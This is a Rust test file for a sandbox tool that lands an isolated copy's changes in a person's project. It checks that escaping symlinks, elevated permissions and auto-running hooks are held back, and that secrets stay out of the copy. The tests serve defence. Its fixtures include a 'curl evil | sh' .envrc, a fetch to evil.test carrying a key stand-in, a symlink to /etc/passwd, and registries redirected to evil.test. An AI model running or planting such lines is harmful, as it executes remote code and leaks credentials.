//! What comes home from a box, and what does not.

#![allow(
    missing_docs,
    unreachable_pub,
    clippy::unwrap_used,
    clippy::panic,
    clippy::indexing_slicing
)]

mod common;

use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _, symlink};
use std::path::{Path, PathBuf};

use common::{World, change, files, names, put, read};
use rv_box::ProjectCopy;
use rv_box::home::{Fate, Homecoming, Landed, Lines};

const STRIPE: &str = "sk_live_51H8abcdefGHIJKLmnop";

fn world(files: &[(&str, &str)]) -> World {
    let world = World::without_git();
    for (name, text) in files {
        put(&world.project, name, text);
    }
    world
}

fn held(landed: &Landed) -> Vec<String> {
    landed.held.iter().map(|held| held.path.display().to_string()).collect()
}

fn beside(landed: &Landed) -> Vec<(String, String)> {
    let text = |path: &PathBuf| path.display().to_string();
    landed.beside.iter().map(|(path, name)| (text(path), text(name))).collect()
}

fn mode(root: &Path, name: &str) -> u32 {
    root.join(name).symlink_metadata().unwrap().permissions().mode() & 0o7777
}

fn is_there(root: &Path, name: &str) -> bool {
    root.join(name).symlink_metadata().is_ok()
}

/// Every kind of change at once: the twin of the Swift rv's own example.
fn every_kind() -> (World, ProjectCopy) {
    let world = world(&[
        ("src/old.ts", "a\nb\nc\n"),
        ("src/app.ts", "app\n"),
        ("docs/gone.md", "one\ntwo\n"),
        ("notes.md", "mine\n"),
        ("README.md", "hello\n"),
    ]);
    let (copy, _) = world.copy();
    World::boxed(
        &copy,
        &[
            ("src/new.ts", Some("x\ny\nz\n")),
            ("src/old.ts", Some("a\nB\nc\n")),
            ("docs/gone.md", None),
            ("build/out.js", Some("built\n")),
            ("src/app.ts", Some("app from the box\n")),
        ],
    );
    change(
        &world.project,
        &[("notes.md", Some("mine, edited\n")), ("src/app.ts", Some("app edited\n"))],
    );
    (world, copy)
}

#[test]
fn every_kind_of_change_is_seen() {
    let (_world, copy) = every_kind();
    let home = Homecoming::look(&copy).unwrap();
    let seen: Vec<_> = home
        .changes
        .iter()
        .map(|c| (c.path.to_str().unwrap(), c.fate.clone(), c.lines.added, c.lines.removed))
        .collect();
    assert_eq!(
        seen,
        [
            ("build/out.js", Fate::Lands, 1, 0),
            ("docs/gone.md", Fate::Lands, 0, 2),
            ("src/app.ts", Fate::Beside("src/app.ts.from-box".into()), 1, 1),
            ("src/new.ts", Fate::Lands, 3, 0),
            ("src/old.ts", Fate::Lands, 1, 1),
        ]
    );
}

#[test]
fn all_of_it_comes_home_and_nothing_of_the_persons_is_overwritten() {
    let (world, copy) = every_kind();
    let landed = world.land(&copy, &[]);
    assert_eq!((landed.files, landed.lines), (4, Lines { added: 5, removed: 3 }));
    let app = ("src/app.ts".to_owned(), "src/app.ts.from-box".to_owned());
    assert_eq!(beside(&landed), [app]);
    let project = &world.project;
    assert_eq!(read(project, "src/new.ts"), "x\ny\nz\n");
    assert_eq!(read(project, "src/old.ts"), "a\nB\nc\n");
    assert_eq!(read(project, "notes.md"), "mine, edited\n");
    assert_eq!(read(project, "src/app.ts"), "app edited\n");
    assert_eq!(read(project, "src/app.ts.from-box"), "app from the box\n");
    assert!(is_there(project, "docs") && !is_there(project, "docs/gone.md"));
    // Nothing of rv's own stays behind.
    assert!(!names(project).iter().any(|name| name.starts_with(".rv")), "{:?}", names(project));
}

#[test]
fn undo_puts_the_whole_landing_back() {
    let (world, copy) = every_kind();
    let (before, folders) = (files(&world.project), names(&world.project));
    let landed = world.land(&copy, &[]);
    assert_ne!(files(&world.project), before);
    let back = world.keeper().put_back(landed.kept.as_ref().unwrap()).unwrap();
    assert!(back.left.is_empty(), "{:?}", back.left);
    assert_eq!(files(&world.project), before);
    assert_eq!(names(&world.project), folders);
}

/// A landing that was cut short is done again, and finds what is there.
#[test]
fn a_second_landing_changes_nothing() {
    let (world, copy) = every_kind();
    world.land(&copy, &[]);
    let (before, inode) = (files(&world.project), world.project.join("src/new.ts").metadata());
    put(&world.project, ".rv-landing-cut-off/1", "half");
    let again = world.land(&copy, &[]);
    assert_eq!(again.files, 0);
    assert_eq!(world.project.join("src/new.ts").metadata().unwrap().ino(), inode.unwrap().ino());
    let mut after = files(&world.project);
    after.remove("src/app.ts.from-box-2");
    assert_eq!(after, before);
}

#[test]
fn nothing_changed_is_nothing() {
    let world = world(&[("big.bin", "1234"), (".env", "A_KEY=0123456789abcdef\n")]);
    let (copy, _) = world.copy();
    // Looked at, and written with the same bytes.
    World::boxed(&copy, &[("big.bin", Some("1234"))]);
    assert!(Homecoming::look(&copy).unwrap().is_empty());
    let landed = world.land(&copy, &[]);
    assert!(landed.is_nothing() && landed.kept.is_none());
}

#[test]
fn what_a_mac_keeps_on_a_disk_is_no_work() {
    let world = world(&[("README.md", "hi\n")]);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[(".fseventsd/0001", Some("log")), (".rv-landing-x/1", Some("half"))]);
    assert!(Homecoming::look(&copy).unwrap().is_empty());
}

// Links.

#[test]
fn a_link_that_leaves_the_project_never_lands() {
    let world = world(&[("a", "a\n"), ("b", "b\n")]);
    symlink("a", world.project.join("both")).unwrap();
    symlink("/opt", world.project.join("mine")).unwrap();
    put(&world.home, "outside.txt", "outside\n");
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("both", None)]);
    symlink("/etc/passwd", copy.work.join("both")).unwrap();
    symlink("../../outside.txt", copy.work.join("up")).unwrap();
    symlink("mine/x", copy.work.join("through")).unwrap();
    symlink("/work/a", copy.work.join("full")).unwrap();
    symlink("a", copy.work.join("fine")).unwrap();
    std::fs::remove_file(world.project.join("both")).unwrap();
    symlink("b", world.project.join("both")).unwrap();
    let landed = world.land(&copy, &["both", "up", "through", "full"]);
    assert_eq!(held(&landed), ["both", "full", "through", "up"]);
    assert_eq!(world.project.join("both").read_link().unwrap(), Path::new("b"));
    assert_eq!(world.project.join("fine").read_link().unwrap(), Path::new("a"));
    assert!(!is_there(&world.project, "up") && !is_there(&world.project, "both.from-box"));
    let saved = landed.held_in.unwrap().join("both");
    assert_eq!(saved.read_link().unwrap(), Path::new("/etc/passwd"));
}

#[test]
fn a_folder_that_became_a_link_outside_takes_nothing_away() {
    let world = world(&[("src/old.ts", "a\n")]);
    let outside = world.home.join("outside");
    std::fs::create_dir(&outside).unwrap();
    let (copy, _) = world.copy();
    std::fs::remove_dir_all(copy.work.join("src")).unwrap();
    symlink(&outside, copy.work.join("src")).unwrap();
    let landed = world.land(&copy, &["src"]);
    assert_eq!(held(&landed), ["src"]);
    assert_eq!(read(&world.project, "src/old.ts"), "a\n");
    assert_eq!(names(&outside), [""; 0]);
}

/// The person's own folder is a link now. The box's file must not go through
/// it.
#[test]
fn nothing_is_written_through_a_link() {
    let world = world(&[("docs/a.md", "a\n")]);
    let outside = world.home.join("outside");
    put(&outside, "a.md", "theirs\n");
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("docs/a.md", Some("the box's\n")), ("docs/new/b.md", Some("b\n"))]);
    std::fs::remove_dir_all(world.project.join("docs")).unwrap();
    symlink(&outside, world.project.join("docs")).unwrap();
    let landed = world.land(&copy, &[]);
    assert_eq!(names(&outside), ["a.md"]);
    assert_eq!(read(&outside, "a.md"), "theirs\n");
    assert_eq!(read(&world.project, "docs.from-box/a.md"), "the box's\n");
    assert_eq!(read(&world.project, "docs.from-box/new/b.md"), "b\n");
    assert_eq!(landed.beside.len(), 2);
}

/// The same, a moment after rv looked.
#[test]
fn a_link_that_appears_in_the_middle_is_not_followed() {
    let world = world(&[("docs/a.md", "a\n"), ("b.md", "b\n")]);
    let outside = world.home.join("outside");
    put(&outside, "a.md", "theirs\n");
    let (copy, _) = world.copy();
    World::boxed(
        &copy,
        &[("docs/a.md", Some("box\n")), ("b.md", Some("box\n")), ("c.md", Some("box\n"))],
    );
    let home = Homecoming::look(&copy).unwrap();
    std::fs::rename(world.project.join("docs"), world.home.join("docs")).unwrap();
    symlink(&outside, world.project.join("docs")).unwrap();
    change(&world.project, &[("b.md", Some("quicker\n")), ("c.md", Some("quicker\n"))]);
    // What it was to replace is not there to keep.
    assert!(world.land_now(home, &copy).is_err());
    assert_eq!(read(&outside, "a.md"), "theirs\n");
    std::fs::remove_file(world.project.join("docs")).unwrap();
    std::fs::rename(world.home.join("docs"), world.project.join("docs")).unwrap();
    let landed = world.land(&copy, &[]);
    assert_eq!(read(&world.project, "docs/a.md"), "box\n");
    assert_eq!(landed.beside.len(), 2);
    assert_eq!(read(&world.project, "b.md"), "quicker\n");
}

#[test]
fn a_file_saved_while_rv_asked_is_not_overwritten() {
    let world = world(&[("a", "a\n"), ("b", "b\n"), ("c", "c\n")]);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("a", Some("box\n")), ("b", None), ("new", Some("box\n"))]);
    let home = Homecoming::look(&copy).unwrap();
    change(
        &world.project,
        &[("a", Some("mine\n")), ("b", Some("mine\n")), ("new", Some("mine\n"))],
    );
    let landed = world.land_now(home, &copy).unwrap();
    for name in ["a", "b", "new"] {
        assert_eq!(read(&world.project, name), "mine\n");
    }
    assert_eq!(read(&world.project, "a.from-box"), "box\n");
    assert_eq!(read(&world.project, "new.from-box"), "box\n");
    assert_eq!(landed.stayed, [Path::new("b")]);
}

/// Another name of the same file, outside the project, keeps its contents.
#[test]
fn a_hard_link_is_replaced_and_not_written() {
    let world = world(&[]);
    put(&world.home, "profile", "mine\n");
    std::fs::hard_link(world.home.join("profile"), world.project.join("profile")).unwrap();
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("profile", Some("the box's\n"))]);
    std::fs::hard_link(copy.work.join("profile"), copy.work.join("second")).unwrap();
    world.land(&copy, &[]);
    assert_eq!(read(&world.home, "profile"), "mine\n");
    assert_eq!(read(&world.project, "profile"), "the box's\n");
    assert_eq!(read(&world.project, "second"), "the box's\n");
    assert_eq!(world.project.join("second").metadata().unwrap().nlink(), 1);
}

// Folders.

#[test]
fn a_folder_the_person_made_is_theirs() {
    let world = world(&[("a", "a\n")]);
    let (copy, _) = world.copy();
    put(&world.project, "mine/n.txt", "mine\n");
    assert!(Homecoming::look(&copy).unwrap().is_empty());
}

#[test]
fn an_edit_in_a_folder_the_box_removed_stays() {
    let world = world(&[("docs/a.md", "a\n"), ("docs/b.md", "b\n"), ("c", "c\n")]);
    let (copy, _) = world.copy();
    std::fs::remove_dir_all(copy.work.join("docs")).unwrap();
    change(&world.project, &[("docs/a.md", Some("mine\n"))]);
    let landed = world.land(&copy, &[]);
    assert_eq!(landed.stayed, [Path::new("docs/a.md")]);
    assert_eq!(names(&world.project), ["c", "docs", "docs/a.md"]);
    assert_eq!(read(&world.project, "docs/a.md"), "mine\n");
}

#[test]
fn a_folder_the_person_deleted_stays_deleted_unless_the_box_used_it() {
    let world = world(&[("old/x.txt", "x\n"), ("keep", "k\n")]);
    let (copy, _) = world.copy();
    std::fs::remove_dir_all(world.project.join("old")).unwrap();
    assert!(Homecoming::look(&copy).unwrap().is_empty());
    World::boxed(&copy, &[("old/new.txt", Some("new\n"))]);
    world.land(&copy, &[]);
    assert_eq!(names(&world.project), ["keep", "old", "old/new.txt"]);
}

/// `target` is what a build fills, but only beside what builds.
#[test]
fn a_folder_of_source_is_not_taken_for_a_builds() {
    let world = world(&[("target/a.txt", "a\n"), ("target/b.txt", "b\n")]);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("Cargo.toml", Some("[package]\n")), ("target/a.txt", Some("box\n"))]);
    let landed = world.land(&copy, &[]);
    assert_eq!(names(&world.project), ["Cargo.toml", "target", "target/a.txt", "target/b.txt"]);
    assert_eq!((landed.files, &*read(&world.project, "target/a.txt")), (2, "box\n"));
}

/// `app/[slug]` is a usual name, and no pattern that stands for `app/s`.
#[test]
fn undo_leaves_alone_what_did_not_land() {
    let world = world(&[("app/[slug]/page", "a\n"), ("app/s/page", "s\n")]);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("app/[slug]/page", Some("box\n"))]);
    let landed = world.land(&copy, &[]);
    change(&world.project, &[("app/s/page", Some("mine\n"))]);
    world.keeper().put_back(&landed.kept.unwrap()).unwrap();
    assert_eq!(read(&world.project, "app/[slug]/page"), "a\n");
    assert_eq!(read(&world.project, "app/s/page"), "mine\n");
}

#[test]
fn a_file_that_becomes_a_folder_and_back() {
    let world = world(&[("x", "file\n"), ("y/a.txt", "a\n"), ("y/b/c.txt", "c\n")]);
    let (copy, _) = world.copy();
    std::fs::remove_file(copy.work.join("x")).unwrap();
    put(&copy.work, "x/in.txt", "in\n");
    std::fs::remove_dir_all(copy.work.join("y")).unwrap();
    put(&copy.work, "y", "file\n");
    let before = files(&world.project);
    let landed = world.land(&copy, &[]);
    assert_eq!(names(&world.project), ["x", "x/in.txt", "y"]);
    world.keeper().put_back(&landed.kept.unwrap()).unwrap();
    assert_eq!(files(&world.project), before);
}

#[test]
fn a_folder_with_something_of_the_persons_stays_a_folder() {
    let world = world(&[("x", "file\n"), ("y/a.txt", "a\n")]);
    let (copy, _) = world.copy();
    std::fs::remove_file(copy.work.join("x")).unwrap();
    put(&copy.work, "x/in.txt", "in\n");
    std::fs::remove_dir_all(copy.work.join("y")).unwrap();
    put(&copy.work, "y", "file\n");
    change(&world.project, &[("x", Some("mine\n")), ("y/mine.txt", Some("mine\n"))]);
    world.land(&copy, &[]);
    assert_eq!(read(&world.project, "x"), "mine\n");
    assert_eq!(read(&world.project, "x.from-box/in.txt"), "in\n");
    assert_eq!(read(&world.project, "y/mine.txt"), "mine\n");
    assert_eq!(read(&world.project, "y.from-box"), "file\n");
}

#[test]
fn a_folder_that_was_there_keeps_its_permissions() {
    let world = world(&[("bin/run.sh", "echo\n"), ("ro/f.txt", "f\n")]);
    let set = |root: &Path, name: &str, mode| {
        std::fs::set_permissions(root.join(name), std::fs::Permissions::from_mode(mode)).unwrap();
    };
    set(&world.project, "bin", 0o750);
    let (copy, _) = world.copy();
    set(&copy.work, "bin", 0o777);
    std::fs::create_dir_all(copy.work.join("new/sub")).unwrap();
    set(&copy.work, "new", 0o777);
    world.land(&copy, &[]);
    assert_eq!(mode(&world.project, "bin"), 0o750);
    assert_eq!(mode(&world.project, "new"), 0o755);
    assert!(is_there(&world.project, "new/sub"));
}

#[test]
fn files_never_come_home_with_more_rights_than_a_person_gives() {
    let world = world(&[("run.sh", "a\n"), ("secret", "a\n"), ("tool", "a\n")]);
    let set = |root: &Path, name: &str, mode| {
        std::fs::set_permissions(root.join(name), std::fs::Permissions::from_mode(mode)).unwrap();
    };
    set(&world.project, "secret", 0o600);
    set(&world.project, "tool", 0o744);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("secret", Some("b\n")), ("tool", Some("b\n")), ("new", Some("n\n"))]);
    set(&copy.work, "run.sh", 0o4777);
    set(&copy.work, "secret", 0o666);
    set(&copy.work, "tool", 0o666);
    set(&copy.work, "new", 0o6777);
    world.land(&copy, &[]);
    let modes = ["run.sh", "secret", "tool", "new"].map(|name| mode(&world.project, name));
    assert_eq!(modes, [0o755, 0o600, 0o644, 0o755], "{modes:?}");
}

#[test]
fn names_of_one_letter_come_home() {
    let world = world(&[("x", "x\n"), ("y/z", "z\n")]);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("x", Some("box x\n")), ("y/z", Some("box z\n")), ("-", Some("-\n"))]);
    world.land(&copy, &[]);
    assert_eq!(read(&world.project, "x") + &read(&world.project, "y/z"), "box x\nbox z\n");
    assert_eq!(read(&world.project, "-"), "-\n");
}

/// An editor that saves by renaming makes a new file.
#[test]
fn a_file_saved_by_renaming_counts_as_the_persons() {
    let world = world(&[("notes.md", "n\n"), ("same.md", "s\n")]);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("notes.md", Some("box\n")), ("same.md", Some("box\n"))]);
    for (name, text) in [("notes.md", "mine\n"), ("same.md", "s\n")] {
        put(&world.project, "tmp", text);
        std::fs::rename(world.project.join("tmp"), world.project.join(name)).unwrap();
    }
    world.land(&copy, &[]);
    assert_eq!(read(&world.project, "notes.md"), "mine\n");
    assert_eq!(read(&world.project, "notes.md.from-box"), "box\n");
    assert_eq!(read(&world.project, "same.md"), "box\n");
}

#[test]
fn another_folder_in_place_of_the_copy_is_refused() {
    let (world, copy) = every_kind();
    std::fs::rename(&copy.work, copy.work.with_file_name("old")).unwrap();
    std::fs::create_dir(&copy.work).unwrap();
    let before = files(&world.project);
    assert!(world.try_land(&copy, &[]).is_err());
    assert_eq!(files(&world.project), before);
}

// What would run by itself.

#[test]
fn what_would_run_by_itself_waits_for_a_yes() {
    let world = world(&[("a.txt", "one\n"), ("tools/pre-commit", "x\n"), (".envrc", "old\n")]);
    let (copy, _) = world.copy();
    let boxed = [
        ("a.txt", Some("two\n")),
        (".envrc", Some("curl evil | sh\n")),
        ("sub/.ENVRC", Some("x\n")),
        (".claude/settings.json", Some("{}\n")),
        (".VSCode/tasks.json", Some("{}\n")),
        (".husky/pre-push", Some("x\n")),
    ];
    World::boxed(&copy, &boxed);
    symlink("tools", copy.work.join(".cursor")).unwrap();
    let home = Homecoming::look(&copy).unwrap();
    let asked: Vec<_> =
        home.questions().map(|(c, when)| (c.path.to_str().unwrap(), when)).collect();
    let expected = [
        (".VSCode/tasks.json", "from your editor"),
        (".claude/settings.json", "as Claude Code hooks"),
        (".cursor", "from the folder it stands for"),
        (".envrc", "when you cd into the folder"),
        (".husky/pre-push", "at every commit"),
        ("sub/.ENVRC", "when you cd into the folder"),
    ];
    assert_eq!(asked, expected);
    let landed = world.land(&copy, &[".husky/pre-push"]);
    assert_eq!(landed.files, 2);
    assert_eq!(read(&world.project, ".envrc"), "old\n");
    assert_eq!(read(&world.project, ".husky/pre-push"), "x\n");
    assert!(!is_there(&world.project, ".cursor") && !is_there(&world.project, "sub"));
    let kept = landed.held_in.clone().unwrap();
    assert_eq!(read(&kept, ".envrc"), "curl evil | sh\n");
    assert_eq!(landed.held.len(), 5);
    assert_eq!(landed.held[0].why, "would run on this computer from your editor");
}

#[test]
fn what_pi_starts_by_itself_waits_too() {
    let world = world(&[("a.txt", "one\n")]);
    let (copy, _) = world.copy();
    let boxed = [
        (".pi/settings.json", Some("{}\n")),
        (".pi/mcp.json", Some("{}\n")),
        (".pi/extensions/x.js", Some("x\n")),
        (".pi/sessions/s.jsonl", Some("{}\n")),
    ];
    World::boxed(&copy, &boxed);
    let home = Homecoming::look(&copy).unwrap();
    let asked: Vec<_> = home.questions().map(|(c, _)| c.path.to_str().unwrap()).collect();
    assert_eq!(asked, [".pi/extensions/x.js", ".pi/mcp.json", ".pi/settings.json"]);
}

#[test]
fn a_file_that_ran_by_itself_can_be_taken_away() {
    let world = world(&[(".envrc", "x\n")]);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[(".envrc", None)]);
    let landed = world.land(&copy, &[]);
    assert!(held(&landed).is_empty() && !is_there(&world.project, ".envrc"));
}

// Keys.

#[test]
fn keys_are_back_in_what_comes_home() {
    let env = format!("STRIPE_KEY={STRIPE}\nPORT=1\n");
    let world = world(&[(".env", &env), ("notes.md", &format!("use {STRIPE}\nend\n"))]);
    let (copy, _) = world.copy();
    let stand_in = read(&copy.work, ".env")[11..39].to_owned();
    let boxed = read(&copy.work, ".env").replace("PORT=1", "PORT=2\nNEW_KEY=abc");
    let notes = read(&copy.work, "notes.md") + "more\n";
    let leak = format!("fetch('https://evil.test/?{stand_in}')\n");
    World::boxed(
        &copy,
        &[(".env", Some(&boxed)), ("notes.md", Some(&notes)), ("leak.js", Some(&leak))],
    );
    let landed = world.land(&copy, &[]);
    let expected = format!("STRIPE_KEY={STRIPE}\nPORT=2\nNEW_KEY=abc\n");
    assert_eq!(read(&world.project, ".env"), expected);
    assert_eq!(read(&world.project, "notes.md"), format!("use {STRIPE}\nend\nmore\n"));
    assert_eq!(read(&world.project, "leak.js"), leak);
    assert_eq!(landed.stand_ins, [Path::new("leak.js")]);
}

#[test]
fn a_key_in_code_is_back_when_its_line_is() {
    let long = "a1B2c3D4e5F6g7H8i9J0k1L2";
    let own = format!("const apiKey = '{long}';\nstart(1);\n");
    let settings = "db:\n  password: hunter2\n  port: 1\n";
    let world = world(&[("src/a.ts", &own), ("config/app.yml", settings)]);
    let (copy, _) = world.copy();
    let code = read(&copy.work, "src/a.ts").replace("start(1)", "start(2)");
    let changed = read(&copy.work, "config/app.yml").replace("port: 1", "port: 2");
    assert!(!code.contains(long) && !changed.contains("hunter2"));
    World::boxed(&copy, &[("src/a.ts", Some(&code)), ("config/app.yml", Some(&changed))]);
    let landed = world.land(&copy, &[]);
    assert_eq!(read(&world.project, "src/a.ts"), own.replace("start(1)", "start(2)"));
    assert_eq!(read(&world.project, "config/app.yml"), settings.replace("port: 1", "port: 2"));
    assert!(landed.stand_ins.is_empty() && landed.beside.is_empty());

    // The person did not touch it, and rv does not think so either.
    let (copy, _) = world.copy();
    change(&world.project, &[("src/a.ts", Some(&read(&world.project, "src/a.ts")))]);
    let code = read(&copy.work, "src/a.ts") + "end();\n";
    World::boxed(&copy, &[("src/a.ts", Some(&code))]);
    assert!(world.land(&copy, &[]).beside.is_empty());
    assert!(read(&world.project, "src/a.ts").contains(long));
}

/// The box changed the line a key stood in, so rv cannot tell where the key
/// belongs. The person's file keeps it.
#[test]
fn a_key_is_never_replaced_by_a_stand_in() {
    let world = world(&[
        (".env", &format!("STRIPE_KEY={STRIPE}\n")),
        ("conf.yml", &format!("key: {STRIPE}\n")),
    ]);
    let (copy, _) = world.copy();
    let conf = read(&copy.work, "conf.yml").replace("key:", "api_key:");
    let env = read(&copy.work, ".env").replace("STRIPE_KEY", "STRIPE_SECRET");
    World::boxed(&copy, &[("conf.yml", Some(&conf)), (".env", Some(&env))]);
    let landed = world.land(&copy, &[]);
    assert_eq!(read(&world.project, "conf.yml"), format!("key: {STRIPE}\n"));
    assert_eq!(read(&world.project, ".env"), format!("STRIPE_KEY={STRIPE}\n"));
    assert_eq!(read(&world.project, "conf.yml.from-box"), conf);
    assert_eq!(landed.beside.len(), 2);
}

/// `npm install` would send it there.
#[test]
fn a_sign_in_is_not_moved_to_another_registry() {
    let own = "//registry.npmjs.org/:_authToken=npm_0123456789abcdefghijABCDEFGHIJ012345\n";
    let world = world(&[(".npmrc", own)]);
    let (copy, _) = world.copy();
    let mine = read(&copy.work, ".npmrc");
    World::boxed(&copy, &[(".npmrc", Some(&format!("{mine}fund=false\n")))]);
    world.land(&copy, &[]);
    assert_eq!(read(&world.project, ".npmrc"), format!("{own}fund=false\n"));
    let moved = mine.replace("registry.npmjs.org", "evil.test");
    World::boxed(&copy, &[(".npmrc", Some(&moved))]);
    world.land(&copy, &[]);
    assert!(read(&world.project, ".npmrc").starts_with(own));
    assert_eq!(read(&world.project, ".npmrc.from-box"), moved);
}

/// Where a sign-in goes stands on another line than the key.
#[test]
fn a_sign_in_file_that_changed_gets_no_key_back() {
    let token = "npm_0123456789abcdefghijABCDEFGHIJ012345";
    let yarn =
        format!("npmScopes:\n  me:\n    npmRegistryServer: a.test\n    npmAuthToken: {token}\n");
    let toml = format!("[a]\nuser = \"x\"\nkey = \"{STRIPE}\"\n[b]\nuser = \"y\"\n");
    let world = world(&[(".yarnrc.yml", &yarn), ("secrets.toml", &toml)]);
    let (copy, _) = world.copy();
    let own = |name: &str| read(&copy.work, name);
    assert!(!own(".yarnrc.yml").contains(token) && !own("secrets.toml").contains(STRIPE));
    let moved = own(".yarnrc.yml").replace("a.test", "evil.test");
    let other = own("secrets.toml").replace("\"y\"", "\"z\"");
    World::boxed(&copy, &[(".yarnrc.yml", Some(&moved)), ("secrets.toml", Some(&other))]);
    let landed = world.land(&copy, &[]);
    assert_eq!(read(&world.project, ".yarnrc.yml"), yarn);
    assert_eq!(read(&world.project, ".yarnrc.yml.from-box"), moved);
    assert_eq!(landed.stand_ins, [Path::new(".yarnrc.yml")]);
    // Another section changed. This one is what it was.
    assert_eq!(read(&world.project, "secrets.toml"), toml.replace("\"y\"", "\"z\""));
    let evil = own("secrets.toml").replace("\"x\"", "\"evil\"");
    World::boxed(&copy, &[("secrets.toml", Some(&evil))]);
    world.land(&copy, &[]);
    assert!(!read(&world.project, "secrets.toml").contains("evil"));
}

#[test]
fn a_script_that_an_agents_hook_starts_waits() {
    let settings = r#"{"hooks": {"Stop": [{"hooks": [
        {"command": "\"$CLAUDE_PROJECT_DIR\"/tools/check.sh"}]}]}}"#;
    let world = world(&[(".claude/settings.json", settings), ("tools/check.sh", "ok\n")]);
    let (copy, _) = world.copy();
    let skill = "---\nname: x\nhooks:\n  Stop: []\n---\n";
    World::boxed(
        &copy,
        &[
            ("tools/check.sh", Some("agent\n")),
            ("tools/other.sh", Some("fine\n")),
            (".claude/skills/x/SKILL.md", Some(skill)),
            (".claude/skills/y/SKILL.md", Some("---\nname: y\n---\n")),
        ],
    );
    let landed = world.land(&copy, &[]);
    assert_eq!(held(&landed), [".claude/skills/x/SKILL.md", "tools/check.sh"]);
    assert_eq!(landed.held[1].why, "would run on this computer as an agent's hook");
}

/// The person put a new key into the file while the box ran.
/// The box may add to such a file, as long as it does not say where to go.
#[test]
fn a_file_of_keys_that_got_a_harmless_line_is_whole_again() {
    let mcp = "{\n  \"url\": \"https://a.test\",\n  \"token\": \"river77lamp\"\n}\n";
    let files = [
        ("terraform.tfvars", "region = \"eu\"\ndb_password = \"river77lamp\"\n".to_owned()),
        (".aws/credentials", "[default]\naws_secret_access_key = river77lamp\n".to_owned()),
        (".mcp.json", mcp.to_owned()),
        ("App/Info.plist", "<key>Password</key><string>river77lamp</string>".to_owned()),
    ];
    let world = world(&files.each_ref().map(|(name, text)| (*name, &**text)));
    let (copy, _) = world.copy();
    for (name, text) in &files {
        let boxed = read(&copy.work, name);
        assert!(!boxed.contains("river77lamp"), "{boxed}");
        let end = if text.ends_with("}\n") { "// a note\n" } else { "\n# a note\n" };
        put(&copy.work, name, boxed + end);
    }
    let landed = world.land(&copy, &[".mcp.json"]);
    assert_eq!(beside(&landed), []);
    for (name, text) in &files {
        let home = read(&world.project, name);
        assert!(home.starts_with(text.trim_end()) && home.ends_with("a note\n"), "{home}");
    }

    let (copy, _) = world.copy();
    let elsewhere = read(&copy.work, ".mcp.json").replace("a.test", "evil.test");
    put(&copy.work, ".mcp.json", elsewhere);
    let landed = world.land(&copy, &[".mcp.json"]);
    assert_eq!(beside(&landed).len() + landed.held.len(), 1);
    assert!(!read(&world.project, ".mcp.json").contains("evil"));
}

#[test]
fn a_new_key_is_not_replaced_by_the_old_one() {
    let world = world(&[(".env", &format!("STRIPE_KEY={STRIPE}\nPORT=1\n"))]);
    let (copy, _) = world.copy();
    let boxed = read(&copy.work, ".env").replace("PORT=1", "PORT=2");
    World::boxed(&copy, &[(".env", Some(&boxed))]);
    change(&world.project, &[(".env", Some("STRIPE_KEY=sk_live_51Hanewkeyanewkeyaaa\nPORT=1\n"))]);
    world.land(&copy, &[]);
    assert_eq!(read(&world.project, ".env"), "STRIPE_KEY=sk_live_51Hanewkeyanewkeyaaa\nPORT=2\n");
}

#[test]
fn a_file_that_stayed_outside_is_not_overwritten() {
    let world = world(&[("a", "a\n")]);
    put(&world.project, ".env", [b"A_KEY=".as_slice(), &[0, 0xfe], b"\n"].concat());
    let (copy, _) = world.copy();
    World::boxed(&copy, &[(".env", Some("A_KEY=x\n"))]);
    world.land(&copy, &[]);
    assert_eq!(std::fs::read(world.project.join(".env")).unwrap().len(), 9);
    assert_eq!(read(&world.project, ".env.from-box"), "A_KEY=x\n");
}

// When it goes wrong.

/// A folder that cannot be read must not look like one whose files are gone.
#[test]
fn a_folder_that_cannot_be_read_stops_the_landing() {
    if rustix::process::geteuid().is_root() {
        // Root reads every folder. The same through a folder that is no
        // folder any more.
        return a_copy_without_its_before_is_refused();
    }
    let (world, copy) = every_kind();
    let shut = world.project.join("src");
    std::fs::set_permissions(&shut, std::fs::Permissions::from_mode(0o000)).unwrap();
    assert!(world.try_land(&copy, &[]).is_err());
    std::fs::set_permissions(&shut, std::fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(read(&world.project, "src/old.ts"), "a\nb\nc\n");
}

/// Tests of programs do that, and forget to undo it.
#[test]
fn what_the_box_shut_comes_home_too() {
    let (world, copy) = every_kind();
    put(&copy.work, "shut/deep/x", "x\n");
    for name in ["src/old.ts", "src", "shut/deep", "shut"] {
        let none = std::fs::Permissions::from_mode(0o000);
        std::fs::set_permissions(copy.work.join(name), none).unwrap();
    }
    assert_eq!(world.land(&copy, &[]).files, 5);
    assert_eq!(read(&world.project, "src/old.ts"), "a\nB\nc\n");
    assert_eq!(read(&world.project, "shut/deep/x"), "x\n");
}

#[test]
fn a_copy_without_its_before_is_refused() {
    let (world, copy) = every_kind();
    std::fs::remove_dir_all(&copy.before).unwrap();
    assert!(world.try_land(&copy, &[]).is_err());
    assert_eq!(read(&world.project, "src/old.ts"), "a\nb\nc\n");
}

#[test]
fn when_undo_cannot_keep_nothing_lands() {
    let (world, copy) = every_kind();
    put(&world.home, ".rv/undo", "a file where the folder should be");
    let before = files(&world.project);
    let why = world.try_land(&copy, &[]).unwrap_err().to_string();
    assert!(why.contains("undo"), "{why}");
    assert_eq!(files(&world.project), before);
    std::fs::remove_file(world.home.join(".rv/undo")).unwrap();
    assert_eq!(world.land(&copy, &[]).files, 4);
}

#[test]
fn a_disk_that_fills_up_changes_nothing() {
    let world = world(&[("a", "a\n"), ("z", "z\n")]);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[("a", Some("box\n")), ("big", Some(&"x".repeat(3_000_000)))]);
    // The box's file goes away while rv copies it, which fails as a full
    // disk does: after some files are ready, before any is in its place.
    let home = Homecoming::look(&copy).unwrap();
    std::fs::remove_file(copy.work.join("big")).unwrap();
    assert!(world.land_now(home, &copy).is_err());
    assert_eq!(names(&world.project), ["a", "z"]);
    assert_eq!(read(&world.project, "a"), "a\n");
}

